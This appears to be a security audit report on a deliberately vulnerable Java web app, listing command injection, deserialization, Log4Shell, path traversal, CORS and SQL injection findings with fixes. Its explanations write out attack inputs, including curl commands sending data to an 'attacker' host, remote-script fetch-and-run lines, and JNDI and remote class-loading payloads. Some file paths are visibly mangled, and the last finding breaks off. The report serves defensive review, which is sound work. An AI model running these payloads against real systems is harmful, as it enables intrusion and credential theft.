
## src/main/java/org/joychou/RMI/Server.java

### [MEDIUM] Unauthenticated RMI registry exposed on all network interfaces (missing access control)
- **File**: `src/main/java/org/joychou/RMI/Server.java:20`
- **CWE**: CWE-306
- **Evidence**:
```java
UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: `LocateRegistry.createRegistry(1099)` starts the RMI registry on the well-known port 1099 bound to all local interfaces, and the Java RMI registry provides no authentication, authorization or transport encryption whatsoever. Any host that can reach port 1099 can:
  - call `registry.list()` / `lookup()` to enumerate and invoke the exported `Hello` service (information disclosure and unauthorized invocation of business logic);
  - call `registry.bind("Hello", maliciousStub)` or `registry.rebind(...)` to replace the legitimate binding with an attacker-controlled remote object. Any client (or the application itself) that later performs `lookup("Hello")` will receive and deserialize the attacker's object graph, enabling a Java deserialization RCE if any gadget chain (e.g. commons-collections, Spring, etc.) is on the classpath — the registry is a classic untrusted deserialization source;
  - bind additional names to stage further payloads.
  There is no `java.rmi.server.RMIClassLoader`/codebase restriction, no firewall/ACL, no TLS (`ssl` config), and no hostname restriction applied to the registry. The fix is to keep the registry off the network (bind it to `localhost` via `LocateRegistry.createRegistry(1099, null, null)` with an `RMIServerSocketFactory`/ACL, or run it inside an SSH tunnel), require clients to authenticate before invoking methods, and enable `java.rmi.server.useCodebaseOnly=true` plus a strict deserialization filter (`ObjectInputFilter`) on both server and client.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via `filepath` request parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/codeinject")
public String codeInject(String filepath) throws IOException {

    String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
    ProcessBuilder builder = new ProcessBuilder(cmdList);
    builder.redirectErrorStream(true);
    Process process = builder.start();
    return WebUtils.convertStreamToString(process.getInputStream());
}
```
- **Explanation**: The `filepath` request parameter is concatenated verbatim into a shell command string that is executed via `sh -c`. Although `ProcessBuilder` is used with an argument array, the third element is a single command string interpreted by the shell, so shell metacharacters are honored. Any unauthenticated client can inject arbitrary commands, e.g. `GET /codeinject?filepath=/tmp;cat /etc/passwd` or `filepath=/tmp;curl http://attacker/$(whoami)`. The command's stdout/stderr is streamed back in the HTTP response, giving full remote command execution and output exfiltration (file read, reverse shell, credential theft, lateral movement). No authentication or authorization check is present on the endpoint.

### [CRITICAL] OS Command Injection via the `Host` HTTP header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/codeinject/host")
public String codeInjectHost(HttpServletRequest request) throws IOException {

    String host = request.getHeader("host");
    logger.info(host);
    String[] cmdList = new String[]{"sh", "-c", "curl " + host};
    ProcessBuilder builder = new ProcessBuilder(cmdList);
    builder.redirectErrorStream(true);
    Process process = builder.start();
    return WebUtils.convertStreamToString(process.getInputStream());
}
```
- **Explanation**: The raw `Host` request header is concatenated into a shell command executed with `sh -c`. An attacker fully controls this header value and can break out of the intended `curl` invocation with shell metacharacters, e.g. `Host: hacked by joychou;cat /etc/passwd` (as documented in the code comment) or `Host: x; curl http://attacker/$(cat /etc/passwd|base64)`. This yields arbitrary command execution on the server with the application's privileges, and the output is returned to the caller. Because the injection is in a header, it can also be triggered through any proxy or client that forwards arbitrary `Host` values, and it bypasses typical WAF rules that only inspect query parameters. The value is also written to the application log unsanitized (log injection / forged log entries, CWE-117).

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] CORS origin reflection with credentials enabled (credentialed cross-origin data theft)
- **File**: `src/main/java/org/joychou/controller/Cors.java:26-31`
- **CWE**: CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)
- **Evidence**:
```java
@GetMapping("/vuln/origin")
public String vuls1(HttpServletRequest request, HttpServletResponse response) {
    String origin = request.getHeader("origin");
    response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
    response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
    return info;
}
```
- **Explanation**: The `Origin` request header is attacker-controlled and is echoed verbatim into `Access-Control-Allow-Origin`, while `Access-Control-Allow-Credentials: true` is set unconditionally. There is no whitelist/validation of the origin at all. Any malicious site can issue `fetch("https://target/cors/vuln/origin", {credentials: "include"})`; the browser will see the attacker's origin echoed back in the ACAO header together with `Allow-Credentials: true`, so it will expose the response body to the attacker's JavaScript while sending the victim's session cookie. This yields full read access to any data returned by the endpoint (and, since the cookie is attached, the request is executed in the victim's authenticated context), enabling session-riding data exfiltration. The fix is to validate the origin against a strict allow-list (e.g. `SecurityUtil.checkURL(origin)` as used elsewhere in this class) and only then emit the ACAO header, and to never combine credentialed CORS with a reflected/unvalidated origin.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Insecure Java Deserialization of Untrusted Cookie Data (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:46`
- **CWE**: CWE-502
- **Evidence**:
```java
String rememberMe = cookie.getValue();
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
in.close();
```
- **Explanation**: The `rememberMe` cookie value is fully attacker-controlled and is Base64-decoded and passed straight into `ObjectInputStream.readObject()` with no class filtering, no `ObjectInputFilter`/JEP-290 allow-list, and no signature/MAC verification. Any serialized Java object graph is accepted. If a gadget chain library is on the classpath (e.g. `commons-collections`, `commons-beanutils`, `spring-core`, `groovy`, `c3p0`), an attacker can craft a payload (e.g. `ysoserial CommonsCollections5`) and send it as the cookie value to obtain remote code execution on the server. The class comment itself documents the exploit command (`java -jar ysoserial.jar CommonsCollections5 "open -a Calculator" | base64`).

### [CRITICAL] Jackson Default Typing Enabled on User-Controlled Input (Polymorphic Deserialization RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:89`
- **CWE**: CWE-502
- **Evidence**:
```java
@RequestMapping("/jackson")
public void Jackson(String payload) {
    ObjectMapper mapper = new ObjectMapper();
    mapper.enableDefaultTyping();
    try {
        Object obj = mapper.readValue(payload, Object.class);
        mapper.writeValueAsString(obj);
    } catch (IOException e) {
        e.printStackTrace();
    }
}
```
- **Explanation**: The `payload` request parameter is bound directly from the HTTP request and deserialized with `mapper.enableDefaultTyping()`, which embeds type information (`["com.sun.rowset.JdbcRowSetImpl",{...}]`) in the JSON and instructs Jackson to instantiate arbitrary classes. With default typing enabled and a vulnerable `jackson-databind` version, an attacker can trigger instantiation of dangerous classes (e.g. `JdbcRowSetImpl` for JNDI injection, `TemplatesImpl` for bytecode execution, or `File`/`URL` for SSRF), leading to RCE or JNDI/LDAP injection. The commented-out payload in the file (`JndiRealmFactory` with `ldap://30.196.97.50:1389/...`) shows the intended attack vector. This endpoint requires no authentication and is remotely reachable.

### [HIGH] Blacklist-Based Deserialization Filter Is Bypassable
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76`
- **CWE**: CWE-502
- **Evidence**:
```java
try {
    AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
    in.readObject();
    in.close();
} catch (InvalidClassException e) {
    logger.info(e.toString());
    return e.toString();
}
```
- **Explanation**: The "security" variant relies on a class-name blacklist implemented in `AntObjectInputStream`. Blacklists are inherently incomplete: they must enumerate every gadget class and every wrapper/loader used to hide the payload (e.g. `sun.reflect.annotation.AnnotationInvocationHandler`, `com.sun.proxy.Proxy`, `BeanShell`, `Groovy`, `Jython`, `C3P0`, `JDK7u21`, `Hibernate1`, `Rome`, `Beanutils1`, `Jdk7u21`), and any new gadget chain or library version bypasses it. Additionally, the exception message is returned to the client, leaking internal class names and helping an attacker refine bypasses. The only robust fix is a strict allow-list (`ObjectInputFilter`/JEP-290) plus cryptographic integrity protection (HMAC) of the serialized data, or replacing Java serialization with a data-only format such as JSON.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Unsafe deserialization of untrusted JSON enables remote code execution (Fastjson autoType gadget chain)
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```java
@PostMapping("/deserialize")
@ResponseBody
public String Deserialize(@RequestBody String params) {
    try {
        JSONObject ob = JSON.parseObject(params);
        return ob.get("name").toString();
    } catch (Exception e) {
        return e.toString();
    }
}
```
```java
String payload = "{\"@type\":\"com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl\", \"_bytecodes\": [\"yv66vgAAADEAOAoAAwAiBwA2BwAlBwAmAQAQc2VyaWFsVmVyc2lvblVJRAEAAUoBAA1Db25zdGFudFZhbHVl...\"]...}";
JSON.parseObject(payload, Feature.SupportNonPublicField);
```
- **Explanation**: The controller takes the raw HTTP request body and hands it straight to `JSON.parseObject(String)`. Fastjson's default `parseObject` honors the `@type` field and will instantiate arbitrary classes listed in the internal allow-list (and, on older/autoType-bypass-vulnerable versions, any class on the classpath, including via `SupportNonPublicField`/`ParserConfig` tricks). The `main()` method in this very file demonstrates a working `TemplatesImpl` gadget payload (`com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl` with `_bytecodes` containing a `Translet` that runs `Runtime.exec("open -a Calculator")`), proving the deployment is exploitable. An unauthenticated attacker can `POST /fastjson/deserialize` with that JSON body (or a variant such as `JdbcRowSetImpl`/`TemplatesImpl` chains) and achieve arbitrary code execution on the server as the application user. The fix is to disable autoType (`ParserConfig.getGlobalInstance().setSafeMode(true)` / `addAccept` allow-list), upgrade Fastjson to a version with autoType disabled by default, and never deserialize untrusted input into arbitrary types (use `JSON.parseObject(params, Feature.SupportAutoType)` only with a strict allow-list, or map to a concrete DTO).

### [LOW] Raw exception message returned to the client (information disclosure)
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:26`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
    return e.toString();
}
```
- **Explanation**: Returning `e.toString()` directly to the HTTP client leaks internal implementation details (exception class names, parsing context, and fragments of the submitted payload) and reflects attacker-controlled content back to the caller. This assists an attacker in fingerprinting the Fastjson version and refining deserialization payloads. A generic error response should be returned instead, with details logged server-side.

## src/main/java/org/joychou/controller/FileUpload.java

### [CRITICAL] Path Traversal leading to Arbitrary File Write (Unrestricted File Upload)
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22
- **Evidence**:
```java
byte[] bytes = file.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: `file.getOriginalFilename()` is fully attacker-controlled and is concatenated directly into the target path with no sanitisation or normalisation check. An attacker can POST a multipart file named `../../../../home/user/.ssh/authorized_keys` (or `../../../etc/cron.d/pwn`, or any writable path) and the endpoint will write the attacker-supplied bytes to that arbitrary location with the permissions of the application process. This yields remote code execution (SSH key planting, cron job, webshell into a served directory) or full application compromise. There is no extension whitelist, no content validation, and no filename randomisation on this endpoint at all.

### [HIGH] Path Traversal in Picture Upload Allows Write Outside Upload Directory
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:144`
- **CWE**: CWE-22
- **Evidence**:
```java
byte[] bytes = multifile.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The "picture only" endpoint performs the same unsanitised concatenation of the client-supplied original filename. The suffix whitelist only constrains the *ending* of the name, not the directory components: a filename such as `../../../../var/www/html/shell.jpg` passes the `.jpg` whitelist and the image-content check, but the file is written outside `/tmp/` into an attacker-chosen directory. This allows placing attacker-controlled content (e.g. a polyglot HTML/JPEG file, or a `.jsp`/`.jspx` file if a double-extension trick is combined with server configuration) inside a web-served or executable directory.

### [HIGH] Arbitrary File Deletion via Unsanitised Path in `deleteFile`
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:107`
- **CWE**: CWE-22
- **Evidence**:
```java
if (!suffixFlag) {
    logger.error("[-] Suffix error: " + Suffix);
    deleteFile(filePath);
    return "Upload failed. Illeagl picture.";
}
...
private void deleteFile(String filePath) {
    File delFile = new File(filePath);
    if(delFile.isFile() && delFile.exists()) {
        if (delFile.delete()) {
```
- **Explanation**: `filePath` is `UPLOADED_FOLDER + fileName` where `fileName` comes from `getOriginalFilename()`. The `deleteFile()` call at line 107 executes *before* any path containment check and is reached precisely when the suffix is *not* in the whitelist — i.e. the attacker deliberately chooses a non-whitelisted extension. Uploading a file named `../../../../etc/passwd` (suffix `.passwd`, rejected) makes the server call `delete()` on `/etc/passwd`; likewise `../../../../app/config/application.yml` would remove the application configuration. This is an unauthenticated arbitrary-file-deletion primitive causing denial of service and potentially security-control bypass (deleting WAF/config/audit files).

### [MEDIUM] Client-Controlled MIME Type Blacklist Allows Upload Bypass
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:123`
- **CWE**: CWE-434
- **Evidence**:
```java
String mimeType = multifile.getContentType(); // 获取MIME类型
...
for (String blackMimeType : mimeTypeBlackList) {
    if (SecurityUtil.replaceSpecialStr(mimeType).toLowerCase().contains(blackMimeType)) {
```
- **Explanation**: The MIME type is taken from the attacker-supplied `Content-Type` part header of the multipart request, so the blacklist check is entirely attacker-controlled and trivially bypassed by sending `Content-Type: image/jpeg` (or `application/octet-stream`) for a non-image payload. The only real content gate is `ImageIO.read()`, which accepts many formats and, more importantly, the *stored* file keeps the original name/extension, so a file that is a valid image to `ImageIO` but is served as `text/html` (or contains HTML/JavaScript in EXIF/metadata or as a polyglot) can be stored and later served from the same origin, enabling stored XSS. A whitelist of expected image MIME types plus server-side content-type forcing and serving uploads from a separate, cookieless origin is required.

### [MEDIUM] Shared Mutable Static State Enables Cross-Request File Deletion / Race Condition
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:36`
- **CWE**: CWE-362
- **Evidence**:
```java
private static String randomFilePath = "";
...
randomFilePath = UPLOADED_FOLDER + uuid + suffix;
...
File excelFile = convert(multifile);
...
boolean isImageFlag = isImage(excelFile);
deleteFile(randomFilePath);
```
- **Explanation**: `randomFilePath` is a static field on a singleton Spring controller, so it is shared by all concurrent requests. Between `convert()` (which sets it) and `deleteFile(randomFilePath)`, another request can overwrite the field, causing request A to delete request B's temporary file (or B's file to be left behind undeleted). This yields a TOCTOU race where the image-content validation (`isImage(excelFile)`) may be applied to one file while a different file is deleted, and it also allows an attacker to force deletion of another user's in-flight upload, breaking the integrity of the validation logic.

### [LOW] Unhandled Exception on Filename Without Extension Causes Error / Minor DoS
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:90`
- **CWE**: CWE-248
- **Evidence**:
```java
String Suffix = fileName.substring(fileName.lastIndexOf("."));
```
- **Explanation**: If the uploaded file has no `.` in its name, `lastIndexOf(".")` returns `-1` and `substring(-1)` throws `StringIndexOutOfBoundsException`, producing an unhandled 500 error. The same pattern exists in `convert()` (line 176). While not directly exploitable, it is a trivially triggerable error path that leaks stack-trace information in some configurations and can be used for log flooding.

## src/main/java/org/joychou/controller/Jwt.java

### [MEDIUM] Session/JWT cookie missing HttpOnly and SameSite flags
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40-45`
- **CWE**: CWE-1004
- **Evidence**:
```java
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The JWT bearer token is written to the `USER_COOKIE` cookie without `cookie.setHttpOnly(true)` (and without a `SameSite` attribute). Because the flag is not set, the token is readable from JavaScript via `document.cookie`. Any XSS flaw elsewhere in the application (or a malicious script injected into the page) lets an attacker exfiltrate `document.cookie`, steal the JWT, and replay it to impersonate the victim against every endpoint that accepts the `USER_COOKIE` token — full account takeover. The missing `SameSite` attribute additionally allows the cookie to be sent on cross-site requests, weakening CSRF protections for state-changing endpoints that rely on this cookie. The token should be marked `HttpOnly` (and `SameSite=Strict`/`Lax`), or the raw token should not be placed in a script-readable cookie at all.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell — attacker-controlled JNDI lookup string passed to Log4j logger (RCE)
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-502
- **Evidence**:
```java
    @RequestMapping(value = "/log4j")
    public String log4j(String token) {
        logger.error(token);
        return token;
    }
```
- **Explanation**: The `token` HTTP query parameter is bound directly from the unauthenticated request and handed verbatim to `logger.error(...)`. No validation, allow-listing, or sanitization of `${...}` message-lookup patterns is performed. If the deployed `log4j-core` is a vulnerable version (< 2.15.0, or 2.15.0–2.16.0 without the `log4j2.formatMsgNoLookups` mitigation / < 2.17.0 for the complete fix), the message lookup mechanism evaluates `${jndi:ldap://attacker/obj}` and performs a JNDI/RMI lookup against an attacker-controlled server, returning a deserialized malicious object (e.g. via LDAP `javaSerializedData` or a remote class-loading gadget) that executes arbitrary code in the application process — full remote code execution, typically as the application user, with outbound LDAP/HTTP traffic leaving the host (blind RCE is still possible via `${jndi:dns://...}`). The endpoint is reachable by anyone without authentication, and the comment in the file itself documents the PoC URL `http://localhost:8080/log4j?token=${jndi:ldap://127.0.0.1:1389/0iun75}`, confirming the exploit path. Remediation: upgrade `log4j-core`/`log4j-api` to ≥ 2.17.1 (or ≥ 2.12.4 for non-JMS/append-using builds), and additionally strip/escape `${` sequences and validate the parameter before logging.

### [MEDIUM] Log injection / CRLF forging via unsanitized user input written to logs
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-117
- **Evidence**:
```java
    public String log4j(String token) {
        logger.error(token);
        return token;
    }
```
- **Explanation**: The raw request parameter is written into the application log without any newline/CRLF stripping or length limit. An attacker can submit `token=%0d%0a2024-01-01 ERROR [admin] Login successful for admin from 10.0.0.1` (or embedded ANSI escape/control characters) to forge additional log lines, spoof security events, hide real attack traces, and corrupt log parsers/SIEM ingestion used for alerting and forensics. This is exploitable regardless of the Log4j version in use, and it also amplifies the JNDI issue by allowing the injected payload to be placed in a context the attacker does not directly control. Fix: sanitize the value (strip CR/LF and control characters, truncate length) before logging, and use parameterized logging (`logger.error("token={}", token)`) with structured logging.

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Arbitrary File Read via Path Traversal (unauthenticated endpoint)
- **File**: `src/main/java/org/main/java/org/joychou/controller/PathTraversal.java:24-27`
- **CWE**: CWE-22
- **Evidence**:
```java
    @GetMapping("/path_traversal/vul")
    public String getImage(String filepath) throws IOException {
        return getImgBase64(filepath);
    }
...
    private String getImgBase64(String imgFile) throws IOException {
        ...
        File f = new File(imgFile);
        if (f.exists() && !f.isDirectory()) {
            byte[] data = Files.readAllBytes(Paths.get(imgFile));
            return new String(Base64.encodeBase64(data));
```
- **Explanation**: The `/path_traversal/vul` handler takes the `filepath` request parameter directly from the client and passes it, unvalidated, into `new File(imgFile)` / `Paths.get(imgFile)`, then reads and returns the file's contents (Base64-encoded). No canonicalization, allow-list, or containment check against a base directory is performed, so an attacker can request any file readable by the JVM process, e.g. `GET /path_traversal/vul?filepath=../../../../../etc/passwd` (as documented in the code comment), or `.../filepath=../../../../../app/config/application.properties` / `.../WEB-INF/classes/application.yml` to steal database credentials, JWT/secret keys, private keys, or source code. The base64 encoding provides no protection — it is trivially decoded by the attacker. This endpoint is exposed by the same controller as the "secured" variant, so unless the whole application is firewalled from the internet, it gives full arbitrary file disclosure (CWE-22 → CWE-200 information exposure).

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Unrestricted QLExpress expression injection leads to remote code execution
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:20-29`
- **CWE**: CWE-94 (Improper Control of Generation of Code / Code Injection)
- **Evidence**:
```java
@RequestMapping("/vuln1")
public String vuln1(HttpServletRequest req) throws Exception{
    String express = WebUtils.getRequestBody(req);
    System.out.println(express);
    ExpressRunner runner = new ExpressRunner();
    DefaultContext<String, Object> context = new DefaultContext<String, Object>();
    Object r = runner.execute(express, context, null, true, false);
    System.out.println(r);
    return r.toString();
}
```
- **Explanation**: The raw HTTP request body is passed verbatim into `ExpressRunner.execute()` with no sandbox, no whitelist of allowed operators/methods and no `QLExpressRunStrategy` hardening applied on this path. QLExpress is a full expression language that supports `new` object instantiation, method invocation and property access on arbitrary JDK classes. The comment in the file itself documents the payload:

```
url = 'http://sb.dog:8888/';
classLoader = new java.net.URLClassLoader([new java.net.URL(url)]);
classLoader.loadClass('Hello').newInstance();
```

An attacker can POST such a script to `/qlexpress/vuln1` to instantiate arbitrary classes (e.g. `java.net.URLClassLoader` to load a remote class, `java.lang.Runtime`/`ProcessBuilder` for command execution, `java.io.File` for arbitrary file read/write). This gives full remote code execution on the server under the application's OS account, plus SSRF/arbitrary file access as secondary impacts. The endpoint is also unauthenticated and the expression result is echoed back to the caller, giving direct feedback for exploitation.

### [MEDIUM] Expression injection with an incomplete, globally shared sandbox in the "secured" endpoint
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:31-43`
- **CWE**: CWE-917 (Improper Neutralization of Special Elements used in an Expression Language Statement)
- **Evidence**:
```java
@RequestMapping("/sec")
public String sec(HttpServletRequest req) throws Exception{
    String express = WebUtils.getRequestBody(req);
    System.out.println(express);
    ExpressRunner runner = new ExpressRunner();
    QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods(true);
    // Can only call java.lang.String#length()
    QLExpressRunStrategy.addSecureMethod(String.class, "length");
    DefaultContext<String, Object> context = new DefaultContext<String, Object>();
    Object r = runner.execute(express, context, null, true, false);
    System.out.println(r);
    return r.toString();
}
```
- **Explanation**: The endpoint still evaluates fully attacker-controlled expressions; the only protection is QLExpress's blacklist-style `forbidInvokeSecurityRiskMethods` flag, which blocks a fixed list of known "risk" methods. This is a deny-list defense that is known to be bypassable in QLExpress (e.g. through `getClass()`/reflection chains, `java.lang.Class` accessors, or `new` instantiation of classes not covered by the blacklist), so it must not be treated as a sandbox. In addition, `QLExpressRunStrategy` holds **global static** state: the configuration applied here is process-wide and permanently mutates the shared runner configuration for every other request/thread in the application (including the already-unsandboxed `/vuln1` path), so the "security" of this endpoint is not scoped to it and can be silently altered by any other code path or library that touches the same static singleton. The safe fix is to not evaluate user-supplied expressions at all, or to use a strictly allow-listed, side-effect-free evaluator with no `new` operator and no reflection-capable objects in the context.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS Command Injection via Runtime.exec
- **File**: `src/main/java/org/oychou/controller/Rce.java:31-36`
- **CWE**: CWE-78
- **Evidence**:
```java
    @GetMapping("/runtime/exec")
    public String CommandExec(String cmd) {
        Runtime run = Runtime.getRuntime();
        StringBuilder sb = new StringBuilder();

        try {
            Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` request parameter is passed unvalidated directly to `Runtime.exec(String)`. Any unauthenticated caller can execute arbitrary OS commands on the server, e.g. `GET /rce/runtime/exec?cmd=curl%20http://attacker/x|sh`. The command output is returned to the caller, giving full interactive RCE with the privileges of the application process. Note `Runtime.exec(String)` does not use a shell, but it still tokenizes on whitespace and executes arbitrary binaries (e.g. `bash -c`), so it is fully exploitable.

### [CRITICAL] OS Command Injection via ProcessBuilder with /bin/sh -c
- **File**: `src/main/java/org/oychou/controller/Rce.java:62-70`
- **CWE**: CWE-78
- **Evidence**:
```java
    @GetMapping("/ProcessBuilder")
    public String processBuilder(String cmd) {
        ...
            String[] arrCmd = {"/bin/sh", "-c", cmd};
            ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
            Process p = processBuilder.start();
```
- **Explanation**: The attacker-controlled `cmd` parameter is handed to `/bin/sh -c`, enabling full shell metacharacter injection: `GET /rce/ProcessBuilder?cmd=;cat%20/etc/passwd;` or `cmd=$(curl%20http://attacker/p.sh|bash)`. The stdout of the command is streamed back to the client, so this is a trivially exploitable unauthenticated RCE.

### [CRITICAL] Remote Code Execution through Nashorn ScriptEngine loading a remote URL
- **File**: `src/main/java/org/oychou/controller/Rce.java:94-100`
- **CWE**: CWE-94
- **Evidence**:
```java
    @GetMapping("/jscmd")
    public void jsEngine(String jsurl) throws Exception{
        // js nashorn javascript ecmascript
        ScriptEngine engine = new ScriptEngineManager().getEngineByName("js");
        Bindings bindings = engine.getBindings(ScriptContext.ENGINE_SCOPE);
        String cmd = String.format("load(\"%s\")", jsurl);
        engine.eval(cmd, bindings);
    }
```
- **Explanation**: The `jsurl` parameter is interpolated into a JavaScript source string and evaluated by the Nashorn engine. `load()` fetches the URL over the network and executes it as JavaScript with full Java interop (`java.lang.Runtime.getRuntime().exec(...)`). An attacker only needs to host a script (e.g. `GET /rce/jscmd?jsurl=http://attacker/evil.js`) to achieve RCE. It is also a blind SSRF primitive (the server will fetch any internal URL) and the string interpolation allows breaking out of the quotes with `"` to inject arbitrary JS.

### [CRITICAL] Unsafe SnakeYAML Deserialization leading to RCE
- **File**: `src/main/java/org/oychou/controller/Rce.java:110-114`
- **CWE**: CWE-502
- **Evidence**:
```java
    @GetMapping("/vuln/yarm")
    public void yarm(String content) {
        Yaml y = new Yaml();
        y.load(content);
    }
```
- **Explanation**: `new Yaml()` uses the default (unsafe) `Constructor`, which instantiates arbitrary Java classes named in the YAML document via reflection. With a gadget chain on the classpath (e.g. `!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://attacker/yaml-payload.jar"]]]]`, as the comment in the code shows), an attacker can load and execute a remote JAR, achieving unauthenticated RCE. The request is a GET with the payload in the query string, so it is also trivially triggered via CSRF/link.

### [CRITICAL] Arbitrary Groovy Code Execution via GroovyShell.evaluate
- **File**: `src/main/java/org/oychou/controller/Rce.java:126-130`
- **CWE**: CWE-94
- **Evidence**:
```java
    @GetMapping("groovy")
    public void groovyshell(String content) {
        GroovyShell groovyShell = new GroovyShell();
        groovyShell.evaluate(content);
    }
```
- **Explanation**: The `content` request parameter is evaluated as a Groovy script with no sandboxing or restriction. Any caller can run arbitrary Java/Groovy code, e.g. `GET /rce/groovy?content="id".execute()` or `content=new%20File("/etc/passwd").text`, resulting in full RCE on the server.

### [MEDIUM] State-changing RCE endpoints exposed over unauthenticated GET (CSRF-exploitable)
- **File**: `src/main/java/org/oychou/controller/Rce.java:30,62,94,110,126`
- **CWE**: CWE-352
- **Evidence**:
```java
    @GetMapping("/runtime/exec")
    public String CommandExec(String cmd) {
```
- **Explanation**: All command-execution endpoints are `@GetMapping` with no authentication, authorization, or CSRF protection, and the payload is carried in the query string. A victim only needs to load a crafted URL (image tag, link, redirect) for the attacker to trigger command execution on the server. Using GET for side-effecting operations also allows the payload to be logged, cached, and leaked via `Referer` headers.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection via string concatenation in JDBC Statement
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```java
// sqli vuln code
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL string executed by a plain `Statement`. An unauthenticated attacker can request `/sqli/jdbc/vuln?username=' or '1'='1` to dump every row of the `users` table, or use `UNION SELECT` / stacked statements / `SLEEP()` time-based payloads to exfiltrate arbitrary data and probe the database. The endpoint additionally writes the returned `username:password` pairs into the HTTP response body, so credentials of all users are disclosed to the attacker.

### [CRITICAL] SQL Injection via misused PreparedStatement (parameter concatenated before prepare)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```java
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);

logger.info(st.toString());
ResultSet rs = st.executeQuery();
```
- **Explanation**: Although a `PreparedStatement` is used, the user input is concatenated into the SQL text *before* `prepareStatement()` is called, so no parameter binding ever happens. The placeholder mechanism is completely bypassed. `GET /sqli/ps/vuln?username=joychou' or 'a'='a` returns all users with their passwords, and `UNION SELECT` payloads allow reading arbitrary tables/columns from the database.

### [HIGH] SQL Injection through MyBatis `${}` interpolation (findByUserNameVuln01)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/vuln01")
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
}
```
- **Explanation**: The unvalidated `username` parameter is passed straight into the MyBatis mapper method `findByUserNameVuln01`, whose documented resulting statement is `select * from users where username = 'joychou' or '1'='1'` — i.e. the mapper interpolates the value with `${}` instead of `#{}`. Any request parameter content is therefore executed as SQL. `GET /sqli/mybatis/vuln01?username=' or '1'='1` returns the full user table (including password column values serialized in the JSON `User` objects), and `UNION SELECT`/error-based/time-based payloads allow full database compromise.

### [HIGH] SQL Injection through MyBatis `${}` interpolation (findByUserNameVuln02)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/vuln02")
public List<User> mybatisVuln02(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln02(username);
}
```
- **Explanation**: Same pattern as `vuln01`: the mapper builds `select * from users where username like '%<input>%'` using string interpolation, so the input is injected into the SQL text. `GET /sqli/mybatis/vuln02?username=joychou' or '1'='1` bypasses the filter and returns all users with credentials; further payloads enable arbitrary data extraction.

### [HIGH] SQL Injection in ORDER BY clause via MyBatis `${}` interpolation (findByUserNameVuln03)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/orderby/vuln03")
public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
    return userMapper.findByUserNameVuln03(sort);
}
```
